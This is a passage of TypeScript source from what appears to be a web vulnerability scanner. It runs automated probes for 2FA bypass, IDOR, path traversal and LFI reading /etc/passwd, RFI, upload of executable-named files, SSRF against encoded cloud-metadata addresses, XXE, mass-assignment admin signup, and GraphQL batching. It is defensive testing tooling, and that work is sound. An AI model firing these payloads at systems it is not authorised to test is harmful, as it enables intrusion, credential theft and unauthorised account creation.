      const baselineFailed = !baseline || baseline.status >= 400 || !hasToken(baseline.text);
      if (!baselineFailed) continue;
      const attempts: Array<[number, string, Record<string, unknown>]> = [
        [65, "response-field manipulation", { otp: "000000", code: "000000", success: true, verified: true, valid: true, isValid: true }],
        [67, "empty-body direct skip", {}],
      ];
      for (const [id, label, bodyObj] of attempts) {
        const res = await post(bodyObj);
        if (res && res.status >= 200 && res.status < 300 && (hasToken(res.text) || /"(success|verified|authenticated)"\s*:\s*true/i.test(res.text))) {
          report(id, { endpoint: path, method: "POST", payload: `POST ${path} ${JSON.stringify(bodyObj)} (${label})`, res, detail: `Wrong code was rejected (${baseline?.status ?? "no response"}) but the ${label} probe was accepted with a token/success — 2FA can be bypassed server-side.` });
          break;
        }
      }
    }
    if (!confirmedIds.has(65) && !confirmedIds.has(67)) passed.push("#65/#67 2FA bypass: wrong-code baseline rejected and manipulation probes issued no token");
  }

  // ---------- #71 horizontal IDOR (non-sensitive routes; sensitive ones covered by Test 2) ----------
  {
    // Same body once the requested id is masked = generic response that merely echoes the id, not per-object data.
    const sameModuloId = (a: string, b: string) => a.replace(/\b1\b/g, "#") === b.replace(/\b2\b/g, "#");
    for (const route of routes.filter((r) => /[:{]/.test(r.path) && r.method === "GET" && !/admin|users|orders/i.test(r.path)).slice(0, 4)) {
      const one = fillParams(route.path, "1");
      const many = fillParams(route.path, "2");
      const r1 = await getRes(`${base}${one}`);
      const r2 = await getRes(`${base}${many}`);
      if (r1 && r2 && r1.status === 200 && r2.status === 200 && /^\s*[{[]/.test(r2.text) && r2.text.includes('"2"') === false && snippet(r2.text) !== snippet(r1.text) && !sameModuloId(r1.text, r2.text)) {
        // Data for an arbitrary id without any auth = horizontal IDOR surface.
        report(71, { endpoint: one, method: "GET", payload: `GET ${many} (no credentials)`, res: r2, detail: `Unauthenticated requests return per-object data for arbitrary ids (id=1 and id=2 both 200 with different bodies) — object-level authorization is not enforced on this route.` });
        break;
      }
    }
    if (!confirmedIds.has(71)) passed.push("#71 horizontal IDOR: no unauthenticated per-object data on sampled routes");
  }

  // ---------- #76/#77 traversal + #78/#79 LFI wrappers ----------
  {
    const fileParams = ["file", "path", "page", "template", "download", "filename", "include"];
    let travDone = false, encDone = false, lfiDone = false;
    const targets = byHint(routes.filter((r) => r.method === "GET"), /file|download|page|template|static|include|view/i).slice(0, 5);
    for (const route of targets) {
      if (travDone && encDone && lfiDone) break;
      const path = paramRoute(route);
      for (const p of [...paramNames(route, fileParams)]) {
        if (travDone && encDone && lfiDone) break;
        const payloads: Array<[number, string]> = [
          [76, "../../../../etc/passwd"],
          [77, "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"],
          [77, "%252e%252e%252fetc%252fpasswd"],
          [78, "/etc/passwd"],
        ];
        for (const [id, tpl] of payloads) {
          if ((id === 76 && travDone) || (id === 77 && encDone) || (id === 78 && lfiDone)) continue;
          const res = await getRes(withParams(path, { [p]: tpl }));
          if (res && res.status !== 404 && PASSWD_RE.test(res.text)) {
            report(id, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=${tpl}`, res, detail: "Response contains /etc/passwd content (root: line) — unsanitized file path reaches the filesystem." });
            if (id === 76) travDone = true;
            if (id === 77) encDone = true;
            if (id === 78) lfiDone = true;
          }
        }
        // Windows: no /etc/passwd there, so try win.ini at increasing traversal depth until it is read.
        for (let d = 1; d <= 8 && !travDone; d++) {
          const tpl = "../".repeat(d) + "Windows/win.ini";
          const res = await getRes(withParams(path, { [p]: tpl }));
          if (res && res.status !== 404 && WIN_INI_RE.test(res.text)) {
            report(76, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=${tpl}`, res, detail: `Response contains Windows win.ini content at traversal depth ${d} — unsanitized path reaches the filesystem.` });
            travDone = true;
          }
        }
        if (!lfiDone) {
          const res = await getRes(withParams(path, { [p]: "php://filter/convert.base64-encode/resource=index" }));
          if (res && res.status !== 404 && (res.text.includes("PD9waHA") || /[A-Za-z0-9+/=]{60,}/.test(res.text) && PASSWD_RE.test(Buffer.from(res.text.match(/[A-Za-z0-9+/=]{40,}/)?.[0] ?? "", "base64").toString("utf8")))) {
            report(79, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=php://filter/convert.base64-encode/resource=index`, res, detail: "php://filter wrapper encoded a server file into the response — LFI via stream wrappers." });
            lfiDone = true;
          }
        }
        if (travDone && encDone) break;
      }
    }
    if (!travDone) passed.push("#76 traversal: /etc/passwd content never returned");
    if (!encDone) passed.push("#77 traversal encoding bypass: encoded variants blocked");
    if (!lfiDone && !confirmedIds.has(79)) passed.push("#78/#79 LFI: no local-file content via path or php://filter");
  }

  // ---------- #80 RFI (server fetched a remote file) ----------
  {
    const route = routes.find((r) => r.method === "GET" && /file|include|page|template|url|fetch/i.test(r.path));
    if (route) {
      const path = paramRoute(route);
      const p = paramNames(route, ["file", "page", "url", "include"])[0] ?? "file";
      const baseRes = await getRes(withParams(path, { [p]: "dh-benign-baseline.txt" }));
      const res = await getRes(withParams(path, { [p]: "https://example.com/" }));
      if (res && baseRes && res.text.includes("Example Domain") && !baseRes.text.includes("Example Domain")) {
        report(80, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=https://example.com/`, res, detail: "Server fetched a fully attacker-controlled remote URL and returned its content inline — remote file inclusion (and SSRF-grade egress)." });
      } else passed.push("#80 RFI: remote URL content never inlined");
    }
  }

  // ---------- #81-84 file upload (harmless canary content only) ----------
  // Write-type check: stores files on the target. Runs only when the "write" group is enabled.
  if (ctx.enabled("write")) {
    const uploadRoutes = postRoutes.filter((r) => /upload|import|avatar|file|attachment/i.test(r.path)).slice(0, 2);
    const boundary = `----DHProbe${canary("B")}`;
    const upload = async (path: string, filename: string, mime: string) => {
      checks++;
      const body = `--${boundary}\r\nContent-Disposition: form-data; name="file"; filename="${filename}"\r\nContent-Type: ${mime}\r\n\r\nDH_UPLOAD_CANARY_8492\r\n--${boundary}--\r\n`;
      return probe(`${base}${path}`, { method: "POST", headers: { "content-type": `multipart/form-data; boundary=${boundary}` }, body });
    };
    for (const route of uploadRoutes) {
      const path = fillParams(route.path);
      const php = await upload(path, "dh-probe.php", "application/x-php");
      if (php && php.status >= 200 && php.status < 300 && php.text.includes("dh-probe.php")) {
        report(81, { endpoint: path, method: "POST", payload: `POST ${path} multipart filename=dh-probe.php (plain-text canary content)`, res: php, detail: "Server accepted and stored a .php-named file and returned its path/URL. Only inert canary text was uploaded — but executable-extension handling is present if the file is web-served." });
      }
      const phtml = php && php.status >= 400 ? await upload(path, "dh-probe.phtml", "text/html") : null;
      if (phtml && phtml.status >= 200 && phtml.status < 300 && phtml.text.includes("phtml")) {
        report(82, { endpoint: path, method: "POST", payload: `POST ${path} multipart filename=dh-probe.phtml`, res: phtml, detail: "Alternate executable extension (.phtml) accepted and stored — blacklist bypass class." });
      }
      const trav = await upload(path, "../dh-probe.txt", "text/plain");
      if (trav && trav.status >= 200 && trav.status < 300 && (trav.text.includes("../dh-probe") || trav.text.includes("..%2f") || trav.text.includes("..\\dh-probe"))) {
        report(84, { endpoint: path, method: "POST", payload: `POST ${path} multipart filename=../dh-probe.txt`, res: trav, detail: "Client-supplied ../ in the multipart filename survived into the stored path returned by the server — upload path traversal." });
      }
      if (php && php.status >= 200 && php.status < 300 && !(/filename/i.test(php.text) && php.text.includes(".jpg"))) {
        // MIME-spoof surface: php name accepted above already implies mime is not the gate for 81;
        // flag 83 only when a .jpg upload carrying script mime is accepted with executable context.
        const jpg = await upload(path, "dh-probe.php.jpg", "application/x-php");
        if (jpg && jpg.status >= 200 && jpg.status < 300 && jpg.text.includes("dh-probe.php.jpg")) {
          report(83, { endpoint: path, method: "POST", payload: `POST ${path} multipart filename=dh-probe.php.jpg Content-Type: application/x-php`, res: jpg, detail: "Double-extension file with a script MIME type was accepted and stored under its full client-supplied name — MIME/extension validation is cosmetic.", severity: "HIGH" });
        }
      }
    }
    if (!uploadRoutes.length) passed.push("#81-84 file upload: no upload routes discovered to probe");
    else if (!confirmedIds.has(81) && !confirmedIds.has(82)) passed.push("#81-84 file upload: executable extensions rejected/not stored");
  }

  // ---------- #89 extra exposed paths + #90 directory listing ----------
  {
    const extraPaths: Array<{ path: string; sign: (t: string) => boolean }> = [
      { path: "/.svn/entries", sign: (t) => /^\d+\s*$/.test(t.slice(0, 40)) || t.includes("svn") },
      { path: "/backup.sql", sign: (t) => /CREATE TABLE|INSERT INTO/i.test(t) },
      { path: "/.env.bak", sign: (t) => /(API_KEY|SECRET|PASSWORD|TOKEN)\s*=/.test(t) },
      { path: "/.env.local", sign: (t) => /(API_KEY|SECRET|PASSWORD|TOKEN)\s*=/.test(t) },
      { path: "/config.php.bak", sign: (t) => t.includes("<?php") },
      { path: "/wp-config.php.bak", sign: (t) => t.includes("<?php") },
    ];
    for (const d of extraPaths) {
      const res = await getRes(`${base}${d.path}`);
      if (res && res.status === 200 && d.sign(res.text)) {
        report(89, { endpoint: d.path, method: "GET", payload: `GET ${d.path}`, res, detail: "Sensitive backup/VCS file is web-readable with matching content signature." });
      }
    }
    if (!confirmedIds.has(89)) passed.push("#89 exposed files: no backup/VCS extras beyond the core discovery set");
    for (const p of ["/uploads/", "/files/", "/static/", "/assets/", "/.git/"]) {
      const res = await getRes(`${base}${p}`);
      if (res && res.status === 200 && (/Index of \//i.test(res.text) || (/Parent Directory/i.test(res.text) && res.text.includes("<a href=")))) {
        report(90, { endpoint: p, method: "GET", payload: `GET ${p}`, res, detail: "Server returned a directory listing for this path — enumerating stored files is trivial." });
      }
    }
    if (!confirmedIds.has(90)) passed.push("#90 directory listing: no listings on common storage paths");
  }

  // ---------- #94 SSRF encoding bypasses ----------
  {
    // ---------- #91 SSRF (basic) — loopback proof, needs no external host or cloud metadata ----------
    // If the endpoint fetches a URL we give it, asking for the target's own "/" must return exactly
    // what a direct GET "/" returns. A bogus URL must differ, so an ignored parameter cannot pass.
    {
      const direct = await getRes(`${base}/`);
      const bogusUrl = `${base}/dh-nonexistent-${canary("SSRF")}`;
      let ssrfDone = false;
      for (const route of byHint(routes.filter((r) => r.method === "GET"), /fetch|url|proxy|feed|image|webhook|remote/i).slice(0, 4)) {
        if (ssrfDone || !direct) break;
        const path = paramRoute(route);
        for (const p of ["url", "fetch", "src", "feed", "imageUrl"]) {
          const self = await getRes(withParams(path, { [p]: `${base}/` }));
          if (!self || self.status !== 200 || self.text !== direct.text) continue;
          const control = await getRes(withParams(path, { [p]: bogusUrl }));
          if (control && control.text === self.text) continue;
          report(91, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=${base}/`, res: self, detail: `Server-side fetch proven: ?${p}=<target's own /> returned the same ${self.text.length} bytes as a direct GET /, while a bogus URL returned different content — the server requested the URL we supplied (loopback SSRF).` });
          ssrfDone = true;
          break;
        }
      }
      if (!ssrfDone) passed.push("#91 SSRF (basic): loopback fetch via URL parameter not observed");
    }

    const metaForms = ["http://2852039166/latest/meta-data/", "http://0xa9fea9fe/latest/meta-data/", "http://[::ffff:a9fe:a9fe]/latest/meta-data/"];
    let done = false;
    for (const route of byHint(routes.filter((r) => r.method === "GET"), /fetch|url|proxy|feed|image|webhook|remote/i).slice(0, 4)) {
      if (done) break;
      const path = paramRoute(route);
      for (const p of ["url", "feed", "imageUrl", "fetch", "src"]) {
        for (const form of metaForms) {
          const res = await getRes(withParams(path, { [p]: form }));
          if (res && res.status !== 404 && METADATA_RE.test(res.text)) {
            report(94, { endpoint: path, method: "GET", payload: `GET ${path}?${p}=${form}`, res, detail: "Encoded-IP form of the cloud metadata address fetched real metadata content — the SSRF filter only understands dotted-decimal notation." });
            done = true;
            break;
          }
        }
        if (done) break;
      }
    }
    if (!done) passed.push("#94 SSRF bypasses: decimal/hex/IPv6-mapped metadata forms returned no metadata");
  }

  // ---------- #95 XXE ----------
  {
    const xmlProbes: Array<[string, RegExp, string]> = [
      ["file:///etc/passwd", PASSWD_RE, "/etc/passwd"],
      ["file:///C:/Windows/win.ini", WIN_INI_RE, "C:\\Windows\\win.ini"],
    ];
    let xxeDone = false;
    for (const route of postRoutes.slice(0, 3)) {
      if (xxeDone) break;
      const path = fillParams(route.path);
      for (const [uri, sig, label] of xmlProbes) {
        const xmlBody = `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "${uri}">]><r><v>&xxe;</v></r>`;
        checks++;
        const res = await probe(`${base}${path}`, { method: "POST", headers: { "content-type": "application/xml", accept: "application/json,text/html" }, body: xmlBody });
        if (res && res.status !== 404 && sig.test(res.text) && !DB_ERROR_RE.test(res.text)) {
          report(95, { endpoint: path, method: "POST", payload: `POST ${path} XXE ${uri} entity`, res, detail: `External XML entity was resolved to ${label} content — XXE file disclosure confirmed.` });
          xxeDone = true;
          break;
        }
      }
    }
    if (!confirmedIds.has(95)) passed.push("#95 XXE: external entity never resolved to /etc/passwd or win.ini content");
  }

  // ---------- #104 already (host probe); #109 mass assignment ----------
  // Write-type check: creates a real account on the target. Runs only when the "write" group is enabled.
  if (ctx.enabled("write")) {
    const regRoutes = postRoutes.filter((r) => /register|signup|sign-up|users|accounts/i.test(r.path)).slice(0, 2);
    for (const route of regRoutes) {
      const path = fillParams(route.path);
      checks++;
      const email = `dh-mass-${canary("U").toLowerCase()}@probe.local`;
      const res = await probe(`${base}${path}`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ email, username: email.split("@")[0], password: "ProbePass123!", name: "DH Probe", role: "admin", isAdmin: true }),
      });
      if (res && res.status >= 200 && res.status < 300 && jsonRoleAdmin(res.text)) {
        report(109, { endpoint: path, method: "POST", payload: `POST ${path} with "role":"admin","isAdmin":true (probe account ${email})`, res, detail: "Server honoured client-supplied privilege fields at registration and returned an admin-role account — mass assignment. (Probe account was created with a random probe address; delete it after review.)" });
        break;
      }
    }
    if (!confirmedIds.has(109)) passed.push("#109 mass assignment: role/isAdmin fields ignored or rejected");
  }

  // ---------- #111 GraphQL batching ----------
  {
    const gqlPaths = [...new Set([...routes.filter((r) => /graphql/i.test(r.path)).map((r) => fillParams(r.path)), "/graphql"])].slice(0, 2);
    for (const path of gqlPaths) {
      checks++;
      const res = await probe(`${base}${path}`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify([{ query: "{__typename}" }, { query: "{__typename}" }, { query: "{__typename}" }]),
      });
      if (res && res.status === 200) {
        try {
          const j = JSON.parse(res.text) as unknown;
          if (Array.isArray(j) && j.length >= 3 && j.every((x) => x && typeof x === "object" && "data" in (x as Record<string, unknown>))) {
            report(111, { endpoint: path, method: "POST", payload: `POST ${path} [3× {"query":"{__typename}"}]`, res, detail: "Server executed all 3 batched operations in one request — batching amplifies brute-force/credential attacks past per-request rate limits." });
            break;
          }
        } catch { /* not batched JSON */ }
      }
    }
    if (!confirmedIds.has(111)) passed.push("#111 GraphQL batching: batched array not executed as multiple operations");
  }

  // ---------- #119 extra header (X-Content-Type-Options) ----------
  {
    if (!ctx.rootHeaders.get("x-content-type-options")) {
      report(119, { endpoint: "/", method: "GET", payload: "GET / response headers", res: null, detail: "X-Content-Type-Options: nosniff is absent — browsers may MIME-sniff responses into an executable context. (CSP/X-Frame-Options coverage is reported by the headers test.)", severity: "LOW", confidence: "potential" });
    } else passed.push("#119 security headers: X-Content-Type-Options present");
  }

  const cov = catalogCoverage();
  if (confirmedIds.size) log("warn", `120-attack suite: ${confirmedIds.size} technique(s) confirmed (${[...confirmedIds].sort((a, b) => a - b).map((i) => `#${i}`).join(", ")})`);
  passed.push(`120-technique catalog: ${cov.active} active + ${cov.passive} passive probes auto-run; ${cov.manual} manual-only (auth/browser/OOB/DoS-class — never auto-fired, no finding without proof)`);
  return { checksRun: checks, passedChecks: passed, coverage: { catalog: cov.total, active: cov.active, passive: cov.passive, manual: cov.manual, confirmed: confirmedIds.size } };
}
